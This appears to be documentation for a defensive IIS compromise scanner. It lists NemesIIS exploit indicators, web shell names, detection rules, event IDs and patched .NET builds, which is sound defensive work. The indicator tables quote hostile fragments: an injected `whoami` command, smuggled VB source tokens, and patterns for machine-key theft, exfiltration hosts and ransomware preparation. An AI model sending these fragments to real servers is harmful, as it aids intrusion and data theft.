| `c=<command>` in the query, such as `c=whoami+>+%TEMP%nms659634.txt` | Command passed in parameter `c` (Medium) | HL |
| `AppContextSwitches` / `_useLegacyPathHandling` in the URL | Payload that switches off legacy path handling from inside the worker process | HL |
| `..%20/` and `..?\..\` path tricks; U+0085 or `%c2%85`, and `%u2028` / `%u201c` style forms | Exploit path variants. HTTP.sys rejects `%u` forms with a 400 before IIS logs them, so they show up in HTTPERR | HL |
| A quote and line separator before `.aspx` answered with 500, where other missing pages give 404 | On a default IIS 10: look at the 500s first | HL |
| `...` (three or more dots) path segments, followed by `/` or `\`; stems of 250+ characters; very long runs of one character | Exploit requests | FE, H, AW |
| `Shared Sub New`, `HttpContext.Current`, `__ctrl` in the URL (spaces may appear as `+`) | VB source smuggled in the path | H, AW |
| VB directives in the URL: `#If`, `#Const`, `#End If`, `#ExternalSource`, `#End ExternalSource` (DF), also as `%23` (Medium) | Both December 9 exploit sources Field Effect compared sent `#If+P=0` and `#Const+P=1` with `Shared+Sub+New` and `Sub+R(__ctrl)`; Arctic Wolf shows the same frame ending in `#EndIf` | FE (update 8), AW |
| `@NEM@` or `%40NEM%40`, `__nem_` (UB), `NEMESIISEND` (SO) or `NEMESISEND` (TN) in a logged request (Medium) | Markers from one source each; not checked against the exploit code | UB, SO, TN |
| `X-VulTriggered` or `hackedhacked` in the URL | Marker of the public PoC: the injected code sets `X-VulTriggered: True` or `X-Marker: hackedhacked` on the reply | AW |
| Probe paths `nemesiis-probe.aspx`, `NonexistantProbe.aspx.js`, `Probe.ashx`, `iisstart.htm.js` (Medium) | Targets of exploit probes; not necessarily files | AW |
| Reply header `X-VulTriggered`; headers `X-Proof`, `X-Whoami`, `X-Out` | Only visible as custom log fields (`NEM-HTTP-008` in the reply, `NEM-HTTP-011` in a request). `X-Rid` is not matched: applications use that name for request ids | AW |
| Requests to `w<8 hex>.aspx`, `_vti_<6 hex>.aspx`, `svc_<6>.aspx`, `settings_prod_*.aspx`, `nxw3b.aspx`, `inject_memshell.aspx`, `win_upd.aspx`, `resp1a2b3.aspx`, `nms_k7p.aspx` | Web shell use | FE, H, K, EL, CY, SO, AW |
| Requests to `ant.aspx`, `lib_<random>.aspx`, `default_<4 letters>.ashx` or any `.q7x` page (Medium: one vendor each, or a short name) | Reported web shells | AW, FE, HL, SR |
| HTTP status 888 (`NEM-HTTP-010`, Medium) | A scanner's successful probe returned 888 with `X-Marker: hackedhacked`. IIS has no status 888: code injected into the page set it | A |
| Header `X-ATOUXL` | Carries the Sorry loader's payload URL. Only visible as a custom log field (`NEM-HTTP-011`). Unit 42 later saw the name change on every run (`X-BEEWOS`, `X-XPRKPD`, `X-JBWHIR`: `X-` and six random capitals) and advises not to rely on it, so this name finds one run only | U42 |
| Requests to `o_<4 to 6 chars>.txt` | Attacker reading command output back | FE, H, GZ |
| `NemesIIS` in a user agent | Public PoC tools (attackers can change it) | TS |
| `CSharpCodeProvider`, `CompileAssemblyFromSource` in the URL | C# compiled in memory by a SharePoint machine-key stealer (part of "VB source in the URL") | LV |
| `/nx.aspx`, `/Nxploited.aspx`, `/z1.aspx` to `/z9.aspx`, `/payload.aspx`, `/cache_y3rso1.aspx` | Requests for single-vendor shell names (Medium) | LV, SR |
| `/nms<hex>.txt` | Command output read back | HF, HL |
| `%u0022`, `%uff0c` in the URL path | A plain quote or a full-width comma, %u-encoded (Medium: one source) | FI |
| `/__nm_<8 hex>_<8 hex>.aspz`, `/ClientWebServic/` | A check of how the server treats an unknown extension, sent before an exploit attempt, and the WSUS path as `nemesiis-go` misspells it (Medium: one source) | FE |
| `X-NxD`, `X-NMSX` (reply); `X-K`, `X-Op`, `X-Exe`, `X-Args`, `X-Dst` (request), where a site logs them | Exploit and loader headers (reply `NEM-HTTP-008`, request `NEM-HTTP-011`) | LV, SR |
| `/nms_probe_<5-6 digits>.aspx`, `/nms_scheme_<digits>.aspx` (after an empty `POST /`, without a User-Agent), `/?nms<4 digits>`, `/NMSPLANT<random>.txt` | The fingerprint probe sent before the exploit, and the Japan operator's check and proof file (Medium) | LV |
| User-Agent `nemesiis-local-guard`, sent from the server itself (a loopback address or the server's own) | NEMGUARD, left behind by an attacker who got in: it exploits the server from the inside to check that the hole is closed to others (`NEM-HTTP-012`, High) | OS, S1 |
| `Range: bytes=<n>-,<n>-` (two open-ended ranges) answered 206; `Range: bytes=0-15, 999999999-`; User-Agent `iis2bleed-audit` | IIS2Bleed range requests, where a site logs the `Range` header (`NEM-HTTP-009`, Medium) | EL, LV |
| Headers `X-Nem`, or `X-K` and `X-Q` together | Commands for the NemMod backdoor, where a site logs them (`NEM-HTTP-011`; as a reply header `NEM-HTTP-008`) | AW |
| Header `X-C2-Key`; reply headers `X-Nms-O1` to `X-Nms-O11` and `X-Nms-F1` | The key of a web shell C2, and the replies of the Japan operator's implant (`NEM-HTTP-011`, `NEM-HTTP-008`). `X-Nonce` and `X-Tok` are not matched: common names | S1, LV |
| A `..` segment right before the `?` and another right after it (`/..?/..`, also with `WebResource.axd` or a cookieless segment) | The CVE-2026-105519 request shape (`NEM-HTTP-013`, Medium): a separate IIS bug, fixed by the December Windows update. Browsers and curl remove dot segments, so normal clients do not send it | MSB, DA |
| `popout.aspx` as the page the exploit compiles | Exchange OWA as the target (one of the compile paths of `NEM-HTTP-001`) | HL |

Exploit spellings change: `...` can become `..%20` (logged as `..+`), `,1)` can become `,%26HF)` (a VB hex number),
and some requests need no cookieless segment (DA). The script accepts these forms.

IIS may write spaces as `+`, replace Unicode with `?` and drop cookieless segments such as
`/(X(A))/`; use HTTPERR, proxy and WAF logs as well (FE). Status codes do not show whether an
attack worked.

OffSeq found 12 of 19 exploit attempts only in HTTPERR. The script reads HTTPERR from the folder
`ErrorLoggingDir` names (Microsoft Learn) and reports HTTPERR logging that is switched off. `.gz`
logs and the `.log` files inside a `.zip` are read in memory; `.bz2` is not.

Behind a load balancer `c-ip` is the balancer. Where a site logs `X-Forwarded-For` as a custom field (UB, MB), the
script takes the client from it when `c-ip` is a private address: the right-most public entry, because the entries to
its left can be forged.

## Behavioural detection rules (engineering heuristics)

These rules are **engineering heuristics**, not vendor signatures. Each looks for a *combination* of
features in a normalized IIS request, never a single generic keyword, and reports an
**ExploitationAttempt** - never confirmed execution. The exceptions are `NEM-HTTP-008`, a header in the server's reply,
and `NEM-HTTP-010`, a status only injected code can set: the server wrote those. HTTP status is deliberately not an input (a 200
does not mean the attempt worked), except in `NEM-HTTP-009`, where a status sequence is the pattern, and `NEM-HTTP-010`. Regular expressions run under a 2-second budget and fail closed,
so a crafted request cannot hang the scan. The matched labels are written to the `MatchedIndicators`
report column.

| Rule | Purpose | Fires when | Severity / Confidence | False-positive notes |
|---|---|---|---|---|
| NEM-HTTP-001 | VB.NET compilation injection | A conditional-compilation (`#If`/`#Const`/`#ExternalSource`) or `Shared Sub New` token (spaces also as `+`) **plus** >=1 of: Unicode control characters, an ASP.NET compile path (WinSxS, `Temporary ASP.NET Files`, `App_Code`, `default.aspx`, `logon.aspx`, `popout.aspx` (HL)), or an evasion structure (traversal, also `..+/`, cookieless, double-encoding) | Medium / Moderate | Needs the anchor token and >=2 indicators, so a URL that merely mentions one keyword does not fire |
| NEM-HTTP-002 | HTTP response manipulation | >=2 distinct server-side response calls (`HttpContext.Current.Response`, `Response.Headers/Write/Flush/End/AddHeader/AppendHeader/Clear`) in one request | Medium / Moderate | A single `Response.Write` in normal app code is ignored; two or more inside a request URL is abnormal |
| NEM-HTTP-003 | Calculated-output execution check | A response-writing or marker-header context **and** a large arithmetic expression carried in the request (the value is never evaluated) | Medium / High | A benign URL containing both a response call and multi-digit arithmetic is very unlikely. The request asks for the sum; only the reply would show it, so this is an attempt |
| NEM-HTTP-004 | Cookieless traversal | A cookieless-session element `(X(...))` **plus** encoded/repeated traversal or repeated separators | Medium / Moderate | Cookieless ASP.NET alone does not fire; traversal must be present too |
| NEM-HTTP-005 | Suspicious ASP.NET target variation | >=3 of: WinSxS, an architecture token (`x86`/`amd64`/`wow64`), an ASP.NET target, repeated separators, or embedded VB source | Medium / Moderate | Requires three independent signals, to keep normal apps quiet |
| NEM-HTTP-006 | Dynamic response-marker header | A `Response.AddHeader/AppendHeader/Headers` call **and** a custom `X-...` marker header of any value | Medium / Moderate | Matches the behaviour (setting a custom header), not the specific `X-Marker` / `X-NemesIIS` names seen in telemetry, so it is not defeated by renaming them |
| NEM-HTTP-007 | Community-reported scanner User-Agent | The User-Agent names a NemesIIS tool: any `nemesis-` or `nemesiis-` name (`Nemesis-Killworld-Go`, `NemesIIS-Killworld-Go/1.0` (R7), `nemesiis-cve-2026-142748-weaponized`, `nemesiis-exec` (360), `nemesiis-go` (HL) and others) `Sploitus.agency` (HL) or `iis-scan/` (LV) | Info / Low | **Community-observed only.** User-Agents are trivially spoofed; this is context, never attribution. The benign Firefox/Chrome UAs reported alongside do not fire |
| NEM-HTTP-008 | Exploit or implant header in the reply | The site logs one of the headers below as a **response** header (`sc(X-NT)`, or an IIS 8.5+ custom field whose `sourceType` in `applicationHost.config` is `ResponseHeader`) and a reply carries a value: the server wrote it | High / Moderate, `PostExploitationActivity` | A site that uses its own header with one of these names |
| NEM-HTTP-011 | Exploit or implant header sent by a client | The same headers as a **request** header (`cs(X-Cmd)`, a `RequestHeader` custom field), or under a field name whose side is not known (`X-Cmd` without `cs()` or `sc()` and no matching entry in `applicationHost.config`, as with `-LogPath`): `X-Cmd` (NA, 360), `X-P`, `X-Marker`, `X-NT` (360), `X-C` (HL, LV), `X-F`, `X-S`, `X-Implant-Token`, `X-NemesIIS` (HL), `X-VulTriggered`, `X-Proof`, `X-Whoami`, `X-Out` (AW), `X-ATOUXL` (U42), `X-NxD`, `X-NMSX` (LV), `X-K`, `X-Op`, `X-Exe`, `X-Args`, `X-Dst` (SR). Standard IIS logs record no custom header: the coverage table then says "Not configured", and no finding is not a clean result. Since 2.13.0 also `X-Nem`, `X-Q` (AW), `X-C2-Key` (S1), `X-Nms-O1` to `X-Nms-O11` and `X-Nms-F1` (LV) | Medium / Moderate, `ExploitationAttempt` | A client chooses its headers, so this shows an attempt, not that the implant answered |
| NEM-HTTP-009 | IIS2Bleed (CVE-2026-145705) attempt (EL) | One client (and server address) sends a GET for an 8.3 short name (`~` and a digit, such as `/WEB~1.CON`) answered 404 with Win32 status 0, and gets a 206 with Win32 status 998 within 30 s before or after. One row per client, with the count. Where a site logs the `Range` header (`cs(Range)` or a custom field): two open-ended byte ranges answered 206 (EL, LV), the over-read range of an attackers' toolkit, `bytes=0-15, 999999999-` (LV), or the User-Agent `iis2bleed-audit` (LV); one row per client and pattern | Medium / Low; two open-ended ranges answered 206: Medium / Moderate | An HTTP.sys bug, not NemesIIS. Needs the `sc-win32-status` field (on by default). Shows an attempt, not that data leaked; the protocol (HTTP/2 or HTTP/3) is not checked |
| NEM-HTTP-010 | HTTP status 888 (A) | The reply has HTTP status 888 | Medium / Moderate, `PotentialExecutionArtifact` | IIS has no status 888; only code in a page can set it. An application that uses 888 for its own replies would match |
| NEM-HTTP-012 | NEMGUARD check sent by the server to itself (OS, S1) | The User-Agent `nemesiis-local-guard` from a loopback address or the server's own address, with no proxy address logged | High / Moderate, `PostExploitationActivity` | NEMGUARD is left behind by an attacker who got in, so the server was compromised even if it now refuses the exploit. A local reverse proxy that does not log the client address could make an outside request look local |
| NEM-HTTP-013 | CVE-2026-105519 request shape (MSB, DA) | A `..` segment right before the `?` and another right after it (`[\/]..?[\/]..`); the indicators name `WebResource.axd` and a cookieless segment when present | Medium / Moderate, `ExploitationAttempt` | A separate IIS bug, fixed by the December Windows update: the finding points to the Windows patch row in step 1. It is not counted as a NemesIIS attempt, so the .NET fix does not rate it Info. Browsers and curl remove dot segments. Tested with log lines only |
| NEM-CORR-001 | Related exploitation sequence | >=2 suspicious requests from one client IP within the correlation window (default 15 min, `-CorrelationMinutes`) | Medium, or High if the cluster contains a High request; the evidence type is that of its most severe request | Correlates by IP and time only; overlapping host-process telemetry is noted as timing overlap, not proof of causation. In-process execution can leave no child process |

### Host rules

| Rule | Purpose | Fires when | Severity / Confidence | False-positive notes |
|---|---|---|---|---|
| NEM-AD-001 | AD discovery with section labels (FE update 9) | >=2 of the labels `~~D~~` ... `~~END~~` in a command line (4688, Sysmon), a script block (4104) or an `o` / `e` output file; or one label next to a discovery command | 2+ labels: High, High confidence under `w3wp.exe`, Moderate otherwise. One label: Medium | FE: the labels do not appear in normal admin commands. Plain discovery commands without labels are only harvest context |
| NEM-APP-001 | Exploit code in an ASP.NET event (TP lab in SG PR #6866, SE, Hayabusa) | Application 1309 (error) or 1310 (compile error, code 3007) from an `ASP.NET` provider whose text has a curly or full-width quote and a comma, or a line separator (also URL-encoded), and a VB statement (`#If`, `#Const`, `#End If`, `#ExternalSource`, `End Sub`, `Shared Sub New`, `HttpContext.Current`). The client address comes from the English label or, in a translated event, from the event data. One row per event ID | Medium / Moderate, `ExploitationAttempt`; 1310 says the request reached the page compiler | Matches characters, not English words, so translated events match too. A successful exploit left no Application event in a public lab test, so no event does not show that nothing ran |
| NEM-ARTEX-001 | ARTEX-style execution marker | `artex-<2-6 digits>`, `ARTEX-P5-` or `ARTEX-FLEET-` (CY) in a command line or script block; also flags a service, task, Run value or running process that carries it | High; High confidence under `w3wp.exe` | Not attribution: the marker can be imitated. The word ARTEX on its own is not matched |
| NEM-ARTEX-002 | Compile-and-execute chain | `w3wp.exe` starts `vbc.exe`, and within 120 s the same `w3wp.exe` (by parent PID) or the compiler starts a shell or recon tool; an `App_Web_*.dll` written near that time is reported as observed, not observed, or not observable | High / Moderate (links inferred from PID and time) | The generic CVE-2026-142748 footprint (MSB); a compile alone is normal and does not fire |
| NEM-ARTEX-003 | Web-shell placement | `sh.aspx` in a web root, rated by how many agree: new in the window, Office Web Apps web root, `srv.exe` (or a command naming `sh.aspx`) seen | Medium / Low (none) to High / High (all three) | Both names are common |
| NEM-ARTEX-004 | Post-exploitation reconnaissance | Vault references, `IPC` / `NETLOGON` / `SYSVOL` share access, the local Azure Arc identity endpoint, potato tools (any `*potato*.exe`, HL) (harvest categories) | High from `w3wp.exe`; potato tools always High; the rest Info otherwise | Everyday admin work when a person runs it |
| NEM-AUDIT-001 | Carrier read, then compile (H) | Event 4663: `w3wp.exe` reads WinSxS `default.aspx`, then within 10 s in the same logon session `w3wp.exe` or `vbc.exe` writes `App_Web_*.dll`, `.vb`, `.cmdline` or `.rsp` under `Temporary ASP.NET Files` | High / High, `PotentialExecutionArtifact`, when the server ran the unpatched code at the time of the read; otherwise Medium / Moderate, `ExploitationAttempt`, with "outcome unknown" (or "probably a blocked attempt" once the fix was active) | Needs file auditing (SACLs) on both paths; most servers have none. The read alone is Medium, as Huntress rates it: a request made IIS open the page |
| NEM-AUDIT-002 | ASP.NET compiler writes (H) | Event 4663: `w3wp.exe` or `vbc.exe` writes (`%%4417`, `%%4418`) generated code under `Temporary ASP.NET Files`; one summary with the count and the time range | Medium / Low | A normal first compile after a deploy or recycle writes the same files: compare the times with the requests in the IIS log |
| NEM-AUDIT-003 | ASP.NET key registry read (H) | Event 4663 on a key under `\Microsoft\ASP.NET\` (HKLM, or the pool's own `HKU\<SID>`) read by `reg.exe`, `powershell.exe` or `pwsh.exe` (query a value `%%4432`, enumerate sub-keys `%%4435`; before 2.14.0 the rule looked for the file codes `%%4416`/`%%4419` and could not match) | Medium / Moderate; at most 50 rows | Needs registry auditing on the key. `w3wp.exe` reading its own keys is normal and not matched; other tools are not matched |
| NEM-AV-001 | Microsoft Defender names (MSB; Microsoft 2022) | A Defender detection in the window whose name Microsoft gave this campaign (`Exploit:Script/IISNemes.*`, `Behavior:Win32/SuspSharePointInstance.G`, `SharePointLoadShell.G`), the Autohunt worm and its loader (`Worm:Win32/IISNemes.*`, `Trojan:Win64/Convagent.DA!MTB` and `.DB!MTB`; the rest of that wide family is not used), another IIS exploit family from its hunting query (`IISAuthBypass`, Medium), CVE-2026-105519 (`Exploit:Win32/IISMemLeak.*`, `Exploit:Script/IISLeak.*`) or IIS module backdoors and web shells (`Backdoor:MSIL/SuspIISModule.*`, `OWAStealer.*`, `GodZillaMod.*`, `Godzela`, `Behavior:Win32/SuspGacInstall.*`, `Trojan:Win32/WebShellTerminal`); or any other detection whose file is under `inetpub`, `wwwroot` or `Temporary ASP.NET Files`, or that Defender saw in `w3wp.exe` (UB). Read from the Defender cmdlets, or from Defender's event log (1116, 1117) when they cannot be used | NemesIIS and backdoor names, and detections in the web server: High / Moderate; CVE-2026-105519: Medium / Moderate. Other detections stay Medium without a rule ID | The backdoor and web-shell names are classes, not NemesIIS attribution. A web root in another folder is not recognised |
| NEM-CACHE-001 | Exploit breakout in the compile cache (H, EL, RL, S1) | In `Temporary ASP.NET Files` or a site's `<compilation tempDirectory>`, written in the window: a `.vb` file with the carrier path, `Shared Sub New` writing the response, a U+2028 line break, a curly quote and two of `#If P=0`, `Sub R(__ctrl)`, `#Const P=1`, `#EndIf` (UTF-8 or UTF-16); or a `.compiled` record whose `virtualPath` closes the VB directive (`",1)` or `&quot;,1)`, a type suffix allowed) and then breaks the line (U+2028, U+2029, U+0085 or an escaped line feed); or an `App_Web_*.dll` whose class name holds VB code (`end_sub_shared_sub_new_` before `windows_winsxs_`) or whose stored page path breaks out the same way, rated like a `.compiled` record | High / High, `PotentialExecutionArtifact`. A `.compiled` record is High only when it was written while the server ran the unpatched code, otherwise Medium (outcome unknown): the record keeps the requested path also when the fix stopped the code in it | Only finds files that still exist: the cache can be cleared, so an empty cache proves nothing. Generated DLL hashes are not stable and are not used |
| NEM-CMD-001 | Attacker tool marker from one vendor (S1, LV, FE, H, TL) | `ARTEX-AVK-` (FE, quoting Blackpoint Cyber), `NEMB1`, `MASSDEPLOY2`, `c2.ashx?op=getbuild`, `Temporary_Listen_Addresses` (S1), `NMSRV12` (LV), `reg query` of `\Microsoft\ASP.NET` (H) or `daemon.exe --config config.json` (TL) in a command line (4688, Sysmon) or a script block (4104) | Medium; Moderate confidence under `w3wp.exe`, Low otherwise | One vendor each. `Temporary_Listen_Addresses` is a real Windows URL reservation that some programs use; administrators query the ASP.NET key too |
| NEM-CMD-002 | Exploit check marker in a command the web server started (HL, GZ, CY, MSB) | `w3wp.exe` (or a program it started) ran a command with `WRITE_OK`, `nemes_ews`, `ZCANARY` or `dnslog.cn`, or with `HELLO_`, `MARKER_` or `echo "===` together with a URL | Medium / Moderate, `PotentialExecutionArtifact` | Only children of the web server; the same words elsewhere are not matched. An application that shells out with these words would match |
| NEM-RAT-001 | RAT command and control (NA) | The owner GUID (High confidence) or `X-Bot-Secret` (Moderate) in a command line or script block; also flags a service, task, Run value or running process that carries them | High | `bots/register` alone is not matched (common path) |
| NEM-HASH-001 | Known malicious file | SHA-256 matches a listed hash | High / High, `ConfirmedArtifact`; the genuine `zoom.exe` outside a Temp folder: Medium / Low | Confirms the file, not the vulnerability used |
| NEM-IIS-001 | IIS configuration tampering (SG, EL, MS22) | In `applicationHost.config` or a `web.config`: `httpLogging dontLog="true"`; `logFile enabled="false"` on a site or in `siteDefaults`; a handler for image or static files with a `type`, a `scriptProcessor` or a module other than `StaticFileModule`; an ISAPI filter outside Windows; a managed module whose type is not `System.*` or `Microsoft.*`; a native module outside Windows and Program Files or not validly signed; a module named `FmMod`, or an extension other than `.aspx` mapped to ASP.NET pages (SR); an assembly named `NemMod`, new in a web root or in the compile cache (AW) | Logging off: Medium, High when the file changed in the window. Handlers, filters, native modules, `FmMod`, page mappings: Medium. Managed modules: Info, Medium when the file changed in the window. `NemMod`: Medium / Moderate | Third-party modules and handlers are common: compare with a known-good list. Windows' own native modules are catalog-signed, which counts as signed |
| NEM-IIS-002 | IIS configuration events (SG, SP, MS22) | `Microsoft-IIS-Configuration/Operational` 29: `httpLogging/@dontLog` set to `true`, a module added that is not one of the 13 built-in modules SigmaHQ lists, or a module removed; 50: changes committed (one count); Application 2282 from IIS: a module DLL failed to load (one row per DLL) | Logging off: High. Module added: Medium. Module removed: Info (SigmaHQ: low). 2282: Medium / Low | The log is off by default. 2282 repeats until the module failure is fixed, and a broken install causes it too |
| NEM-IIS-003 | IIS tampering commands (SG, EL, MS22) | HTTP logging switched off, an IIS module or GAC install, app pool passwords or connection strings read out, IIS or HTTPERR logs deleted (harvest categories, any parent) | Logging off: always High. The rest: High from `w3wp.exe`, Medium otherwise | Admins install modules, read app pool settings and clean up old logs |
| NEM-LOAD-001 | WScript.Shell loaded by the web server (TL; TP lab in SG PR #6866) | Sysmon 7: `w3wp.exe` loaded `wshom.ocx` from System32 or SysWOW64 (one row with the count) | Medium; Moderate confidence, Low when classic ASP is installed | Needs Sysmon image-load logging for that DLL, which most configurations leave out. Old ASP and ASP.NET applications that use `WScript.Shell` load it too |
| NEM-NET-001 | Network indicator | Connection, DNS, hosts file (comment lines are skipped) or firewall log entry for a listed IP or domain; a 1316 from a listed address | This server connecting out (Sysmon 3, DNS cache, hosts file, a firewall `SEND` line, also when dropped): High / Moderate. Inbound (a firewall `RECEIVE` line, a 1316) or no direction in the log: Medium. Live connection: High only when its process is itself a finding, otherwise Medium. `filebin.net`, `files.catbox.moe` or a scanner IP on a shared range (360, HL) alone: Medium / Low | Addresses change hands. The firewall log is read with its own `#Fields:` line, in local time |
| NEM-PERSIST-001 | Run-key indicator name | Run value `WinComponent`, `WinHealthMonitor`, `WinHost` (EL), `suFvKXWtWck` (A) or `WinNetCacheSvc` (AW); a value that starts `dllhost.exe` or `fontdrvhost.exe` outside the Windows system folders (BZ, FG); `WinUpdate` or `WinComponent` with a random suffix (FE) | High / Moderate; the random suffix Medium | Name or path only |
| NEM-PERSIST-002 | MyDaemon miner persistence (TL, OS) | The service `MyDaemon`; a scheduled task described exactly `Background agent.` whose action runs `watchdog.cmd`; a Run value that starts `watchdog.cmd`; `MyDaemon-Agent.lnk` in a Startup folder | Medium / Moderate, `Persistence` | Names and a description only; other software could use them |
| NEM-RANSOM-001 | Ransomware artefacts (360, AW) | `svchost.<random>.exe` in System32 or SysWOW64; files ending `.wxx` or `.rox` (Weaxor; `.rox` and `C:\bootmgr.rox` from SO), `.sorry`, `.tmpab` (AW) or `.tmpac` (H, U42) in Temp folders or web roots | Fake svchost: High / Moderate (its hash is checked too); extensions: High / High | Windows never uses a dotted `svchost` name; the extensions are only looked for where the script already walks |
| NEM-RANSOM-002 | Ransomware preparation (360) | Shadow copy or backup deletion; database service stop, log clearing, Defender switched off or the High performance power plan (harvest categories) | Deletion: High from any parent; tampering: High from `w3wp.exe`, Medium otherwise | Admins stop SQL Server and clear logs during maintenance |
| NEM-RANSOM-003 | Logs cleared, protection off (360) | System 104 / Security 1102 (a log was cleared), Defender 5001 / 5010 / 5012 (protection switched off) | Medium; High when two or more different logs are cleared within 10 minutes | Admins clear a log now and then |
| NEM-RANSOM-004 | Program kept from starting (SO, FE) | Under `Image File Execution Options`, a program has `MinimumStackCommitInBytes` of 64 MB or more, or a backup, Synology, Baidu or Aliyun program has a `Debugger` | Medium / Moderate | Windows itself sets 32768 for `svchost.exe`. The entry has no date, so it can be older than this campaign. An administrator can block a program this way too |
| NEM-SHELL-001 | Web shell reply fields (HR) | A web file new or changed in the window, or a compiled file in `Temporary ASP.NET Files` written in the window, contains both `x64proc=` and `x64os=` (ASCII or UTF-16) | High / Moderate | Older web files are not read, so a shell placed before the window is missed. A diagnostics page that prints these two names would fire |
| NEM-SQL-001 | SQL Server command execution (360) | `sqlservr.exe` starts a shell or script host; Application 15457 switches `xp_cmdshell`, `Ole Automation Procedures`, `clr enabled` or `external scripts enabled` from 0 to 1 | Shell: High / Moderate; option: Medium / Moderate | Some admin tools use `xp_cmdshell` |
| NEM-VS-001 | ViewState deserialized with the server's key (SA) | Application 1316 or 1309 names a ysoserial.net gadget type: `TextFormattingRunProperties`, `ActivitySurrogateSelector`, or `ObjectDataProvider` with `ViewState`, `LosFormatter` or `ObjectStateFormatter` in the same message. The lines where ASP.NET copies request data (`Client IP`, `Port`, `Referer`, `Path`, `User-Agent`, `ViewState`, `Request URL`, `Request path`, `User host address`, `User`) are left out first. At most 20 events are listed | Medium / Low, `PotentialExecutionArtifact` | Applications do not name these types, but an exception message can still quote client text (a page name, for example). The project's own heuristic, from SA's pack, not a vendor signature. Read the exception: when it names the type as the type being read, rotate the machine keys |

The behavioural rules are derived from publicly reported NemesIIS behaviour (Field Effect, Huntress,
Rapid7, TrustedSec and others in [SOURCES.md](SOURCES.md)) but are the project's own detection
logic, meant to catch variations of the observed attacks rather than a fixed payload. Tune or
disable an individual rule if a specific application trips it.

## Event IDs

| Event | Meaning |
|---|---|
| Security 4688 / Sysmon 1 | Process started by `w3wp.exe` |
| Security 4663 | `w3wp.exe` read WinSxS `default.aspx` (FE); compiler writes in `Temporary ASP.NET Files` and `reg.exe` or PowerShell reading the ASP.NET key registry (`NEM-AUDIT-001` to `003`, H). Needs file and registry auditing set beforehand |
| Security 4720 / 4732 | Local account created (`svc_iis*`, `nmsadm` and `svc32` are IoCs) / member added to Administrators or Remote Desktop Users (A) |
| System 7045 / Security 4697 | Service installed |
| Security 4698 / TaskScheduler 106 | Scheduled task created. A task with an indicator name keeps that rating (the Sorry ransomware task deletes itself, so these events may be its only trace) |
| PowerShell 4104 | Script block (download cradles, harvesting) |
| Application 1316 | ViewState rejected: a forged ViewState, a page kept open across a key change, or malformed input. The event does not show whether the machine-key check was reached. One row per source address, Medium (also from a listed address, which is marked); Info when all its failures fall within 24 hours after the machine key last changed (EL). A ysoserial.net gadget type in the text is `NEM-VS-001` (SA) |
| System 104 / Security 1102 | An event log was cleared (`NEM-RANSOM-003`) |
| Defender 5001 / 5010 / 5012 | Real-time protection or scanning switched off (`NEM-RANSOM-003`) |
| Defender 1116 / 1117 | Malware detected / action taken: the detection history for `NEM-AV-001` when the Defender cmdlets cannot be used (UB) |
| Application 15457 | SQL Server option changed: `xp_cmdshell` and similar switched on (`NEM-SQL-001`) |
| Application 1309 | ASP.NET error "Cannot use a leading .. to exit above the top directory": the exploit's traversal reached ASP.NET (HL, citing a public IOC set). One summary, Medium / Low (Medium / Moderate when a listed IP sent it). English message text only. A ysoserial.net gadget type in any 1309 is `NEM-VS-001` (SA). Exploit code in the event text is `NEM-APP-001`. In a public lab test only the rejected attempt wrote 1309; the successful one wrote no Application event (TP) |
| Application 1310 | ASP.NET compile error (code 3007): with exploit code in its text, the request reached the page compiler and the compile failed (`NEM-APP-001`; SE saw these from exploit addresses on a victim) |
| Sysmon 7 | Image loaded: `w3wp.exe` loading `wshom.ocx` (`NEM-LOAD-001`, TL). Only where Sysmon logs that DLL |
| IIS-Configuration/Operational 29 / 50 | IIS configuration changed: 29 names the setting and its new value (logging off, module added or removed), 50 only says a change was committed (`NEM-IIS-002`; SG, MS22). Off by default |
| Application 2282 | An IIS module DLL failed to load (`NEM-IIS-002`, SP) |

## Fixed versions (December 8, 2026)

From Microsoft's MSRC update guide (revision 2.2 of 2026-12-23, which only made the updates offered to Hyper-V systems;
the builds did not change). The file build is the reliable check; some KBs
never show in the installed-update list, and an installed update only counts after a restart.

| .NET Framework | Fixed `System.Web.dll` build |
|---|---|
| 3.5 | 2.0.50727.8990 (Server 2016 / Win10 1607), .9077 (Server 2019 / Win10 1809), .9192 (Server 2022 and later, Win10 21H2+, Win11) |
| 4.6.2 – 4.7.2 | 4.7.4152.0 |
| 4.8 | 4.8.4813.0 |
| 4.8.1 | 4.8.9366.0 (4.8.10011.0 on Windows 11 26H2) |

| Windows | .NET 3.5 and 4.6.2–4.7.2 | .NET 3.5 and 4.7.2 | .NET 3.5 and 4.8 | .NET 3.5 and 4.8.1 |
|---|---|---|---|---|
| Server 2016, Win10 1607 | KB5134786 | | KB5137295 (4.8 only) | |
| Server 2019, Win10 1809 | KB5137290 (4.6.2–4.7.2) | KB5137290 | KB5137289 | |
| Server 2022 | | | KB5137287 | KB5137284 |
| Server 2025 | | | | KB5137282 |
| Win10 21H2 / 22H2 | | | KB5137288 | KB5137285 |
| Win11 23H2 | | | | No published fix: MSRC dropped KB5137286 by 2026-12-11, and Microsoft's link for it leads to October's update. The file build decides |
| Win11 24H2 / 25H2 | | | | KB5137282 |
| Win11 26H1 | | | | KB5137297 (4.8.1), KB5138063 (3.5) |
| Win11 26H2 | | | | KB5137299 |

Windows Server 2012 and 2012 R2 have no row in Microsoft's table: no fix is listed. The related
HTTP.sys bug CVE-2026-145705 ("IIS2Bleed") is fixed by the December Windows cumulative update,
not by the .NET update. It leaks `web.config` (including an explicit `machineKey`) over HTTP/2 or HTTP/3, and patching does not
invalidate keys that already leaked. Microsoft's advisory says since 2026-12-16 that it "has reliable evidence of exploitation of this
vulnerability", and CISA added it to the KEV catalog the same day (due 2026-12-19). Step 1 of the script says when a server lacks this fix. Lupovis (2026-12-14) has data from one crew that ran
it over HTTP/3 against internal IIS servers of a victim it already controlled, two to three days after the patch; whether a key
leaked there is not known. Internal IIS servers need the update too, not only those that face the internet. Talos, Unit 42, Wiz and Elastic describe the requests
(an 8.3 short name such as `WEB~1.CON` answered 404, then multi-range requests answered 206 over HTTP/2 or HTTP/3) but publish
no IPs or hashes. The script reports Elastic's pattern as an attempt, `NEM-HTTP-009` (see [SOURCES.md](SOURCES.md)).
